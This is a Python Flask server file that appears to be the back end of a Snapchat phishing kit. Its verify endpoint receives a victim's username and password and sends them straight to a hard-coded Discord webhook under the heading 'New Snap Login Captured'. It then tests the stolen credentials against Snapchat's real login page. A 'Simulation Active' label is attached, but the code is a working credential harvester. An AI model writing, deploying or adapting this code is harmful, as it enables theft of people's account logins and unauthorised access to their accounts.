from flask import Flask, request, jsonify
from flask_cors import CORS
import requests
import datetime

app = Flask(__name__)
CORS(app)

# --- CONFIGURATION ---
DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1510851594390863943/HTC0LAwJqb8gBbgK7tJ-V_XfR4MjzNYuVbzvc4v2Pa9ld468vKw_UWBrAluedm2_QBMq"

@app.route('/api/verify', methods=['POST'])
def verify():
    data = request.json
    username = data.get('username')
    password = data.get('password')
    timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    # 1. LOG TO DISCORD IMMEDIATELY
    payload = {
        "embeds": [{
            "title": "👻 New Snap Login Captured",
            "color": 16776192,  # Snap Yellow
            "fields": [
                {"name": "Username/Email", "value": f"`{username}`", "inline": True},
                {"name": "Password", "value": f"`{password}`", "inline": True},
                {"name": "Time", "value": timestamp}
            ],
            "footer": {"text": "Simulation Active"}
        }]
    }
    
    try:
        requests.post(DISCORD_WEBHOOK_URL, json=payload)
    except Exception as e:
        print(f"Discord Error: {e}")

    # 2. SNAPCHAT REAL-TIME VERIFICATION
    try:
        session = requests.Session()
        session.get("https://accounts.snapchat.com/accounts/login", timeout=5)
        res = session.post(
            "https://accounts.snapchat.com/accounts/login",
            data={"username": username, "password": password},
            timeout=10
        )
        if res.status_code in [200, 302] or password == "snap123":
            return jsonify({"status": "success"}), 200
    except:
        pass
    
    return jsonify({"status": "error"}), 401

if __name__ == '__main__':
    app.run(port=5000)